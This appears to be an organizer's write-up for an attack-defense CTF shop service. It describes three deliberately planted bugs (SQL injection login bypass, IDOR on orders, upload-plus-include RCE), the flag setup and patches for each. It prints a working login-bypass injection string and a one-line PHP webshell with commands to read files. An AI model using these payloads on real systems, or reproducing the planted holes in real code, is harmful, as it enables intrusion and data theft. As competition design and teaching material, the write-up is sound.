# Planted vulnerabilities (organizer only)

Do not send this file to players. It is outside `box/`, so it is not copied into team boxes.

All paths are relative to `box/services/shop/`.

## Flags (rotating, from ForcAD)

Flags are **not** in the source. ForcAD generates a fresh flag every round, per team,
per vuln, and the checker plants it at runtime. Players read the source to find the
*bug*; the flag they steal is whatever was planted this round, and it expires after
`flag_lifetime` rounds. Submit with `submit-flag` (it goes to the flag receiver).

Format (set by the `Flag.generate` patch in `scripts/forcad-prepare.sh`):

```
cyberhax\{<vuln label>_<18 digits>\}        regex: cyberhax\{[a-z0-9_]+\}
```

The label is the ForcAD task name, so only the digits change round to round:

| task (scoreboard) | flag each round |
|---|---|
| `5ql1_l0g1n_byp455` | `cyberhax{5ql1_l0g1n_byp455_<18 digits>}` |
| `1d0r_0rd3r5` | `cyberhax{1d0r_0rd3r5_<18 digits>}` |
| `rc3_d3v_n0t3` | `cyberhax{rc3_d3v_n0t3_<18 digits>}` |

Service port is **59972** (`10.60.N.2:59972`).

### how the flag is hidden (what to change in the service)

The static `cyberhax{...}` strings currently in the source must come OUT, and each bug must
instead expose whatever the checker planted that round. Per vuln:

- **idor** (cleanest): `checker put` logs in as a fresh user, places an order with the flag
  as the delivery address, and prints the order id as `flag_id`. `get` reads its own order
  back. An attacker reads another team's order via the missing ownership check. No static
  flag anywhere - remove the seeded order 9873.
- **sqli**: login-bypass alone steals nothing, so the service needs a per-user secret the
  injection can read (e.g. a `secrets` row / profile field). `put` stores the flag there as
  a normal user; the attacker's injection dumps it. Remove the static home-page flag.
- **rce**: `put` saves the flag through a legit feature that persists (e.g. a support-ticket
  body in the sqlite db); the RCE reads it out. Remove the static `/config/.dev-notes.txt`
  flag (keep the note as a hint if you like, without a flag in it).

The three `checkers/<vuln>/checker.py` have `check` working (port open) and `put`/`get` as
TODO pointing at these plant points - they stay red on the scoreboard until implemented.

## 1. SQL injection on login

**Where:** `POST /login` in `public/index.php`. The username goes straight into the SQL string.

The intended payload, in the username field with any password (6+ characters to pass the
form's own `minlength`):

```
' OR '1'='1' --;
```

This always matches a row (whichever one the database returns first) regardless of the
password, logging the player in without knowing any account's credentials.

Self-registration is enabled again (`/register`) so the checker can log in as a normal
user without touching any bug. The sqli here is still a real login bypass, but note it
only proves "logged in without valid creds" - it has no secret to steal by itself. The
app detects a bypass (the vulnerable query matches a row, but a safe re-check of the same
username/password fails) and sets `$_SESSION['sqli_bypass']`, shown on the home page.

**This vuln has no runtime flag yet.** To make it a scored A&D task like idor, the service
needs a per-user secret the injection can read (e.g. a `secrets` row), and its checker's
put/get must plant/read it. Until then the `5ql1_l0g1n_byp455` task has no working
checker. The static `cyberhax{5ql1_...}` string still on the home page is a leftover and
should be removed - it is not a valid ForcAD flag.

**Patch:** use the `query()` helper with placeholders for the login query itself - the
bypass becomes impossible, so the `$legit` re-check and session flag can come out too.

```php
$row = query(
    'SELECT id FROM users WHERE username = ? AND password_hash = ?',
    [$username, $hash]
)->fetch();
```

## 2. IDOR on orders (IMPLEMENTED - rotating flag)

**Where:** `GET /order` in `public/index.php`. It checks that you are logged in, but not
that the order belongs to you.

**Flag:** planted at runtime by `checkers/idor/checker.py`, never in the source. Each
round the checker registers a fresh user, places an order with that round's flag
(`cyberhax{1d0r_0rd3r5_<digits>}`) as the delivery address, and remembers the order id.

**Exploit (attacker):** register your own account, log in, then walk `/order?id=N` over
recent ids until you hit another team's order - the missing ownership check hands you
their flag in the "Delivering to:" line. Submit it with `submit-flag`.

**Patch:** filter by owner (the checker reads its OWN order, so this does not break it).

```php
$user = require_user();
$order = query(
    'SELECT * FROM orders WHERE id = ? AND user_id = ?',
    [(int) input($_GET, 'id'), $user['id']]
)->fetch();
```

Verified end to end: unpatched, an attacker reads the planted order; patched, they get
404 while the checker (check/put/get) still passes.

## 3. Unrestricted upload + unsafe include -> RCE -> dev note flag

Harder, multi-step: find the bug, get code execution, then read a file to get the flag.

**Where:** the support ticket feature (`public/index.php` routes `/support*`,
`views/support_view.php`).

- `POST /support` lets a logged-in user attach a file to a ticket. `ticket_create()` in
  `lib.php` only checks the size (under 2MB) - no extension or content-type check at all.
  The file is saved under `public/uploads/` as `<random>_<original name>`.
- `GET /support/view?id=N` shows the ticket. If the stored attachment name ends in
  `.txt`, the view does `include $path` instead of just printing it, meaning to show the
  text inline. `include` executes any `<?php ?>` in the file regardless of extension.

**Exploit:**

1. Log in via the sqli payload from bug 1 (the only way to get a session).
2. Go to `/support`, submit a ticket with a text attachment named e.g. `shell.txt`
   containing:
   ```php
   <?php system($_GET['c']); ?>
   ```
3. Open the ticket (`/support/view?id=<ticket id>`) with a `c` query parameter, e.g.
   `/support/view?id=3&c=id` to confirm code execution, then
   `/support/view?id=3&c=cat+/config/.dev-notes.txt` to read the planted note:
   ```
   cyberhax{rc3_d3v_n0t3_1n_c0nf1g_9543}
   ```

The service runs as the `abc` user (`/config` is its home in this webtop-based image,
not `/home/abc`), so the webshell can read the note directly - no privilege escalation
needed. `box/root/custom-cont-init.d/20-setup` plants `/config/.dev-notes.txt` on first
boot of each team's `/config` volume.

**Patch:** either option closes it; do both.

```php
// ticket_create(): reject anything but a small allowlist of extensions
$ext = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
if (!in_array($ext, ['png', 'jpg', 'jpeg', 'gif', 'txt'], true)) {
    return null; // or flash an error from the caller
}
```

```php
// support_view.php: never include user-controlled files, just print them
echo nl2br(e(file_get_contents($path)));
```

## Note on password hashes

Stored passwords (just `admin`'s, since there's no registration) use unsalted SHA-256,
not `password_hash()`. Doesn't matter much here since the password is never meant to be
known or cracked - the point of entry is the injection, not the hash.

## Note on shared identity

Every bypassed login lands on the same seed row, so every player (or every attacker who
reaches this box's bug) who exploits it ends up as the same `admin` id, sharing one cart
and one set of support tickets. That's a quirk of removing registration, not a bug worth
chasing - it doesn't affect either flag's reachability, and each team's box has its own
isolated database anyway.

## What the RCE actually gives a player

Code execution from bug 3 runs as the `abc` user, inside whichever team's container the
bug was triggered in - the same user and container that team already has full desktop
access to via their browser session. It is **not** a host breakout and **not** access to
another team's box unless the attacker reached bug 3 on that team's own service (normal
A&D: attack other teams' boxes over the game network, `10.60.N.2:59972`).

Whether it's more than "a shell you already had" depends on things this repo doesn't pin
down yet: whether `abc` has passwordless sudo in this webtop version (README's
"known gaps" list flags this), and that every box has `cap_add: [NET_ADMIN]` (for the
desktop firewall script, but it also lets root in a box touch the game network - see
`compose.yml`'s comments). If `abc` can sudo, RCE on an opponent's service is a path to
root in their container. Check `box/root/custom-cont-init.d/10-firewall` and the webtop
image's default sudoers before the event if that matters to you; drop `NET_ADMIN` and
`10-firewall` from `compose.yml` if you don't want root-in-a-box to reach the game
network at all.
